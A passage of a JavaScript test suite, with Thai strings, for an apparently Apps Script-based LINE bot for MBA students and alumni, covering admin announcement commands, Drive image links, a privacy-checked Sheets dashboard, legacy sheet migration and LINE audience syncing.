  ok(/หมดเวลา/.test(lastReply().messages[0].text), 'double tap send does not resend');
  // cancel removes uploaded photo
  hook([pbEv('adm:new', 'U_admin')], props.WEBHOOK_KEY); hook([textEv('ทดสอบยกเลิก', 'U_admin')], props.WEBHOOK_KEY);
  hook([pbEv('adm:skip', 'U_admin')], props.WEBHOOK_KEY); hook([imgEv('U_admin')], props.WEBHOOK_KEY);
  const imgId = JSON.parse(cache['adm:U_admin']).imageId;
  hook([textEv('ยกเลิก', 'U_admin')], props.WEBHOOK_KEY);
  ok(!cache['adm:U_admin'] && !files[imgId], 'cancel clears draft and trashes its photo');
  hook([imgEv('U_alice')], props.WEBHOOK_KEY);
  ok(!files['F' + (fileSeq + 1)], 'photos from non-admins are not saved');
  // list + hide
  hook([pbEv('adm:list', 'U_admin')], props.WEBHOOK_KEY);
  const hideBtn = JSON.stringify(lastReply()).match(/adm:hide:(\d+):งานรวมรุ่น MBA 2570/);
  ok(hideBtn, 'latest list has hide button');
  hook([pbEv(hideBtn[0], 'U_admin')], props.WEBHOOK_KEY);
  ok(!truthy(G.readRows_('Announcements').find(x => x.title === 'งานรวมรุ่น MBA 2570').show), 'hide unticks แสดง');
  hook([pbEv('adm:hide:2:ชื่ออื่น', 'U_admin')], props.WEBHOOK_KEY);
  ok(/ถูกย้ายหรือแก้ไข/.test(lastReply().messages[0].text), 'stale hide refused');
  hook([pbEv('adm:stats', 'U_admin')], props.WEBHOOK_KEY);
  ok(/สถิติ 7 วัน/.test(lastReply().messages[0].text) && /ศิษย์เก่า 2/.test(lastReply().messages[0].text), 'stats in LINE');

  // --- Drive folder: picture shows directly in LINE ---
  ok(ctx.driveImageUrl_({ getId: () => 'P1', getMimeType: () => 'application/pdf', getSharingAccess: () => 'ANYONE_WITH_LINK' }) === 'https://lh3.googleusercontent.com/d/P1=w1200', 'link-shared PDF → first-page picture');
  ok(ctx.driveImageUrl_({ getId: () => 'J1', getMimeType: () => 'image/jpeg', getSharingAccess: () => 'ANYONE' }).endsWith('J1=w1200'), 'public JPG → picture');
  ok(ctx.driveImageUrl_({ getId: () => 'X1', getMimeType: () => 'image/png', getSharingAccess: () => 'PRIVATE' }) === '', 'private file → no picture (sharing untouched)');
  ok(ctx.driveImageUrl_({ getId: () => 'Z1', getMimeType: () => 'application/zip', getSharingAccess: () => 'ANYONE' }) === '', 'zip → no picture');
  const m2 = ctx.announcementMessages_({ title: 'T', detail: '', image: 'https://lh3.googleusercontent.com/d/P1=w1200' });
  ok(m2.length === 2 && m2[0].previewImageUrl.endsWith('=w480') && !m2[1].contents.hero, 'push: picture + text (no duplicate hero)');

  // --- Dashboard ---
  sheets.Events._data.splice(1, 0, ['2024-01-01 10:00:00', 'oldoldoldold', 'นักศึกษาปัจจุบัน', 'พิมพ์/กดเมนู', 'ตารางเรียน', '', 'ใช่']);
  const trig = [];
  ctx.ScriptApp.getProjectTriggers = () => trig.slice();
  ctx.ScriptApp.newTrigger = fn => ({ timeBased: () => ({ everyHours: h => ({ create: () => { const x = { getHandlerFunction: () => fn, h }; trig.push(x); return x; } }) }) });
  ctx.openDashboard();
  const D = books[props.DASHBOARD_ID];
  const tabs = ['Dashboard', 'รายละเอียด', 'd_daily', 'd_actions', 'd_unans', 'd_users', 'calc'];
  ok(D && tabs.every(n => D.getSheetByName(n)) && !D.getSheetByName('Sheet1') && !D.getSheetByName('สรุป'), 'dashboard tabs created');
  ok(['d_daily', 'd_actions', 'd_unans', 'd_users', 'calc'].every(n => D._sheets[n]._hidden) && !D._sheets.Dashboard._hidden, 'data tabs hidden, Dashboard visible');
  ok(!sheets.Events._data.some(r => r[1] === 'oldoldoldold'), 'events older than 1 year purged');
  const dash = JSON.stringify(Object.values(D._sheets).map(x => x._data));
  ok(!/U_alice|U_alum|U_auto|U_admin|สมชาย|สมศรี|somsri|somchai|0891112222|081-234-5678/.test(dash), 'dashboard has no personal data');
  ok(!D._sheets.d_daily._data.some(r => r.length > 7) && !/[0-9a-f]{12}/.test(JSON.stringify(D._sheets.d_daily._data)), 'no user hash in data tabs');
  const du = D._sheets.d_users._data;
  const usersOf = (d, g) => (du.find(r => r[0] === d && r[1] === g) || [])[2];
  ok(usersOf(30, 'ทุกกลุ่ม') > 0 && usersOf(30, 'ทุกกลุ่ม') >= usersOf(30, 'นักศึกษาปัจจุบัน') && usersOf(365, 'ทุกกลุ่ม') >= usersOf(7, 'ทุกกลุ่ม') && du.length === 1 + 4 * 5, 'distinct users per period × group');
  ok(D._sheets.d_daily._data.length > 1 && D._sheets.d_daily._data.slice(1).every(r => r[0] instanceof Date), 'real dates (filters compare dates)');
  ok(D._sheets.d_unans._data.some(r => /\[ตัวเลข\]/.test(r[2])), 'unanswered questions listed (masked)');
  ok(D._sheets.d_actions._data.some(r => r[2] === 'FAQ') && D._sheets.d_actions._data.some(r => r[2] === 'เมนู' && r[3] === 'คำถาม (FAQ)'), 'menu topics + FAQ questions');
  const DB = D._sheets.Dashboard._data;
  ok(DB[11][17] === 120 && DB[14][17] === 2 && /^อัปเดต \d+ \S+ 25\d\d \d\d:\d\d น\.$/.test(DB[1][15]), 'snapshot (friends 120, alumni 2) + Thai update time');
  ok(DB[14][15] === 'ศิษย์เก่ายืนยันแล้ว' && !(DB[15] || [])[15] && !(DB[15] || [])[17] && !JSON.stringify(DB).includes('ศิษย์เก่ารออนุมัติ"'), 'snapshot has 4 rows (no alumni-pending row)');
  ok(D._sheets.calc._data[0][1] instanceof Date && /SWITCH\(B2/.test(D._sheets.calc._data[2][1]), 'calc: data date + period formula');
  ok(/d_users!/.test(DB[5][1]) && /SUMIFS\(d_daily!/.test(DB[5][5]) && DB[5][15] === '30 วันล่าสุด' && DB[8][15] === 'ทุกกลุ่ม', 'KPI formulas + default filters');
  ok(!D._refErr, 'every formula names a tab that already exists (no #REF!)');
  ok(D._sheets.Dashboard._charts.every(c => !('chartArea' in c) && c.setNumHeaders && c.setNumHeaders[0] === 1), 'charts: header row set, no chartArea option (Sheets draws nothing with it)');
  ok(D._sheets.Dashboard._charts.length === 2 && trig.filter(x => x.getHandlerFunction() === 'refreshDashboard' && x.h === 1).length === 1, '2 charts (usage, groups) + hourly trigger');
  ok(D._sheets.Dashboard._protection && D._sheets.Dashboard._protection._warn === true && D._sheets.Dashboard._protection._unprot.join() === 'P6:R6,P9:R9', 'dashboard protection: warning only, filter cells left free (no warning when picking a filter)');
  ok(/calc!J2/.test(DB[25][9]) && /SPARKLINE\(calc!K2,.*"max",MAX\(calc!\$K\$2:\$K\$9\).*#0A1F5C/i.test(DB[25][10]) && /calc!K2/.test(DB[25][13]) && /calc!J9/.test(DB[32][9]) && /SPARKLINE\(calc!K9/.test(DB[32][10]), 'top menus: 8 rows of name + navy in-cell bar + count');
  D._sheets.Dashboard._data[5][15] = '7 วันล่าสุด'; // staff picked a filter
  ctx.openDashboard();
  ok(D._sheets.Dashboard._charts.length === 2 && trig.length === 1 && Object.keys(books).length === 3 && D._sheets.Dashboard._data[5][15] === '7 วันล่าสุด', 'refresh is idempotent + keeps the chosen filter');
  // ขอบกราฟสีการ์ดผ่าน Sheets API (เมื่อเปิดบริการไว้)
  let cid = 100; sent.sheetsApi = [];
  const dashSh = D._sheets.Dashboard;
  dashSh.getParent = () => D;
  dashSh._charts.forEach(c => { c.getChartId = () => ++cid; });
  ctx.Sheets = {};
  ok(ctx.chartBorders_(dashSh) === true && sent.sheetsApi.length === 1 && sent.sheetsApi[0].url === 'https://sheets.googleapis.com/v4/spreadsheets/' + D.getId() + ':batchUpdate' && sent.sheetsApi[0].auth === 'Bearer GTOKEN' &&
    sent.sheetsApi[0].body.requests.length === 2 && sent.sheetsApi[0].body.requests.every(r => r.updateEmbeddedObjectBorder.fields === 'colorStyle' && r.updateEmbeddedObjectBorder.objectId > 100), 'chart borders: one Sheets API call (REST, script token), a request per chart');
  sent.sheetsApiFail = true;
  ok(ctx.chartBorders_(dashSh) === false, 'Sheets API errors (e.g. 403) are logged, not thrown');
  delete sent.sheetsApiFail; delete ctx.Sheets; sent.sheetsApi = [];
  ok(ctx.chartBorders_(dashSh) === false && sent.sheetsApi.length === 0, 'no Sheets service → skipped, no API call');
  const chartsBefore = D._sheets.Dashboard._charts.slice();
  const builtKey = props.DASHBOARD_LAYOUT;
  cache.dash_busy = '1'; props.DASHBOARD_LAYOUT = '';
  ok(/DASH|SHEET/.test(ctx.refreshDashboard()) && D._sheets.Dashboard._charts[0] === chartsBefore[0], 'a refresh already running → the second one skips');
  delete cache.dash_busy;
  // Sheets timeout ตอนสร้างแท็บ Dashboard ในรอบแรก → ลองใหม่เองแล้วได้ครบ
  const realInsert = D.insertSheet; let failed = 0;
  D.insertSheet = n => { if (n === 'Dashboard' && !failed++) throw new Error('Service Spreadsheets timed out'); return realInsert(n); };
  props.DASHBOARD_LAYOUT = ''; ctx.refreshDashboard();
  D.insertSheet = realInsert;
  ok(failed === 2 && D._sheets.Dashboard._charts.length === 2 && !D._sheets._building && builtKey && props.DASHBOARD_LAYOUT === builtKey, 'a Sheets timeout while rebuilding → retried once, full layout built');
  props.DASHBOARD_LAYOUT = '';
  D.insertSheet('สรุป'); D.insertSheet('คำถามยอดนิยม');
  ctx.refreshDashboard();
  ok(!D.getSheetByName('สรุป') && !D.getSheetByName('คำถามยอดนิยม') && tabs.every(n => D.getSheetByName(n)) && D._sheets.Dashboard._charts.length === 2, 'old dashboard tabs replaced by the new layout');
  // --- upgrade on an existing install ---
  for (let i = sheets.Config._data.length - 1; i >= 0; i--) if (sheets.Config._data[i][0] === 'ADMIN_LINE_IDS') sheets.Config._data.splice(i, 1);
  sheets.Config._data.filter(r => r[0] === 'CONSENT_TEXT').forEach(r => { r[1] = ctx.LEGACY_CONSENT_FOR_TEST; });
  const msg = ctx.upgradeAlumniDashboard();
  ok(/อัปเกรดเรียบร้อย/.test(msg) && sheets.Config._data.some(r => r[0] === 'ADMIN_LINE_IDS'), 'upgrade adds ADMIN_LINE_IDS');
  ok(/ศิษย์เก่า/.test(G.getConfig_().CONSENT_TEXT) && /ไม่เกิน 1 ปี/.test(G.getConfig_().CONSENT_TEXT), 'consent text mentions alumni + chat log retention');
  // pending alumni who is actually a current student can still verify by email
  verifyAs = { sub: 'U_rej', name: 'R' };
  for (const k in cache) if (k.startsWith('otp')) delete cache[k];
  api('requestOtp', { email: 'rej.student@ubu.ac.th' });
  r = api('verifyOtp', { email: 'rej.student@ubu.ac.th', code: codeFromMail(), profile: { ...profile, studentId: '6600000001' }, photo });
  ok(r.ok && r.state === 'verified' && api('status').state === 'verified', 'pending/rejected alumni can verify as current student');
  verifyAs = { sub: 'U_alice', name: 'Alice' };

  const CB = books[props.CONTENT_SHEET_ID];
  // --- live sheet migration: "ส่งถึง" dropdown → two ticks before แสดง ---
  const legacy = makeSheet('Announcements', {});
  legacy._data.push(['วันที่', 'หัวข้อ', 'รายละเอียด', 'ลิงก์', 'ลิงก์รูป (https)', 'แสดง', 'ส่งเข้า LINE เมื่อ', 'ที่มา (ไฟล์ Drive)', 'ส่งถึง'],
    ['2026-12-01', 'ก', '', '', '', true, 'x', '', 'ศิษย์เก่า'], ['2026-12-02', 'ข', '', '', '', false, '', '', 'ทุกคน'], ['2026-12-03', 'ค', '', '', '', true, '', '', '']);
  ok(ctx.ensureAudienceCols_(legacy) === true, 'legacy sheet migrated');
  const LH = legacy._data[0];
  ok(LH.indexOf('ส่งนักศึกษาปัจจุบัน') === 5 && LH.indexOf('ส่งศิษย์เก่า') === 6 && LH.indexOf('แสดง') === 7 && LH.indexOf('ส่งถึง') < 0, 'ticks inserted before แสดง, ส่งถึง removed');
  ok(JSON.stringify(legacy._data.slice(1).map(x => [x[5], x[6], x[7]])) === JSON.stringify([[false, true, true], [true, true, false], [false, false, true]]), 'old choices converted, แสดง kept');
  ok(ctx.ensureAudienceCols_(legacy) === false && legacy._data[0].length === LH.length, 'migration is idempotent');

  // --- LINE OA audiences (pick recipients when broadcasting in the LINE OA app) ---
  delete props.LINE_AUDIENCES; delete sheets.LineAudience; sent.aud = [];
  const audIds = g => G.readRows_('Students').filter(x => x.status === (g === 'alumni' ? 'ศิษย์เก่า' : 'ยืนยันแล้ว') && x.line_user_id).map(x => x.line_user_id).sort();
  let audOut = ctx.syncLineAudiences(false, 12);
  const creates = sent.aud.filter(x => x.method === 'post');
  ok(creates.length === 2 && creates.some(x => /นักศึกษาปัจจุบัน/.test(x.body.description)) && creates.some(x => /ศิษย์เก่า/.test(x.body.description)), 'two audiences created (students, alumni)');
  const alumCreate = creates.find(x => /ศิษย์เก่า/.test(x.body.description));
  ok(JSON.stringify(alumCreate.body.audiences.map(a => a.id).sort()) === JSON.stringify(audIds('alumni')), 'alumni audience = verified alumni ids');
  ok(sent.aud.every(x => x.url.startsWith('https://api.line.me/v2/bot/audienceGroup')), 'JSON audience endpoints on api.line.me');
  const audState = JSON.parse(props.LINE_AUDIENCES);
  ok(audState.students.id && audState.alumni.id && sheets.LineAudience && audOut.length === 2, 'audience ids saved + uploaded list kept in main file');
  sent.aud = [];
  ctx.syncLineAudiences(false, 12);
  ok(sent.aud.length === 0, 'no change → no LINE calls');
  // a current student becomes alumni: alumni gets an add now, students audience rebuilt only at night
  const stD = sheets.Students._data, stH = stD[0], stI = stD.findIndex(x => x.includes('U_alice'));
  stD[stI][stH.indexOf('สถานะ')] = 'ศิษย์เก่า';
  audOut = ctx.syncLineAudiences(false, 12);
  ok(sent.aud.length === 1 && sent.aud[0].method === 'put' && sent.aud[0].body.audienceGroupId === audState.alumni.id && sent.aud[0].body.audiences[0].id === 'U_alice', 'new alumnus added to existing alumni audience');
  ok(audOut.some(x => /สร้างกลุ่มใหม่คืนนี้/.test(x)), 'removal waits for the night');
  sent.aud = [];
  ctx.syncLineAudiences(false, 3);
  ok(sent.aud.some(x => x.method === 'post' && /นักศึกษาปัจจุบัน/.test(x.body.description) && !x.body.audiences.some(a => a.id === 'U_alice')) && sent.aud.some(x => x.method === 'delete' && x.url.endsWith('/' + audState.students.id)), 'night: students audience rebuilt without alumnus, old one deleted');
  ok(!sent.aud.some(x => x.method === 'delete' && x.url.endsWith('/' + audState.alumni.id)), 'alumni audience untouched');
  // expiring audience renewed; deleted audience re-created
  const st2 = JSON.parse(props.LINE_AUDIENCES);
  st2.alumni.created = Math.floor(Date.now() / 1000) - 151 * 86400; props.LINE_AUDIENCES = JSON.stringify(st2);
  sent.aud = [];
  ctx.syncLineAudiences(false, 4);
  ok(sent.aud.some(x => x.method === 'post' && /ศิษย์เก่า/.test(x.body.description)), 'audience older than 150 days renewed at night');
  const st3 = JSON.parse(props.LINE_AUDIENCES); st3.alumni.id = 999; props.LINE_AUDIENCES = JSON.stringify(st3);
  stD[stI][stH.indexOf('สถานะ')] = 'ยืนยันแล้ว';
  { const j = stD.findIndex(x => x.includes('U_auto')); stD[j][stH.indexOf('สถานะ')] = 'ศิษย์เก่า'; }
  sheets.LineAudience._data.splice(sheets.LineAudience._data.findIndex(r => r[1] === 'U_auto'), 1);
  sent.aud = [];
  ctx.syncLineAudiences(false, 12);
  ok(sent.aud.some(x => x.method === 'put' && x.body.audienceGroupId === 999) && sent.aud.some(x => x.method === 'post' && /ศิษย์เก่า/.test(x.body.description)), 'audience deleted in LINE OA → re-created');
  const msgAud = ctx.syncLineAudiencesNow();
  ok(/กลุ่มเป้าหมาย/.test(msgAud) && /UBS MBA · ศิษย์เก่า/.test(msgAud), 'menu explains where to pick the audience in LINE OA');

  // --- upgrade puts ALUMNI_APPROVAL in the staff Settings tab ---
  const setD = CB._sheets.Settings._data;
  for (let i = setD.length - 1; i >= 0; i--) if (setD[i][0] === 'ALUMNI_APPROVAL') setD.splice(i, 1);
  for (let i = sheets.Config._data.length - 1; i >= 0; i--) if (sheets.Config._data[i][0] === 'ALUMNI_APPROVAL') sheets.Config._data.splice(i, 1);
  const upMsg = ctx.upgradeAlumniDashboard();
  ok(setD.some(r => r[0] === 'ALUMNI_APPROVAL' && r[1] === 'อัตโนมัติ') && !sheets.Config._data.some(r => r[0] === 'ALUMNI_APPROVAL') && /แท็บ Settings/.test(upMsg), 'upgrade adds ALUMNI_APPROVAL to content Settings');
}
console.log('PASS', n, 'checks');
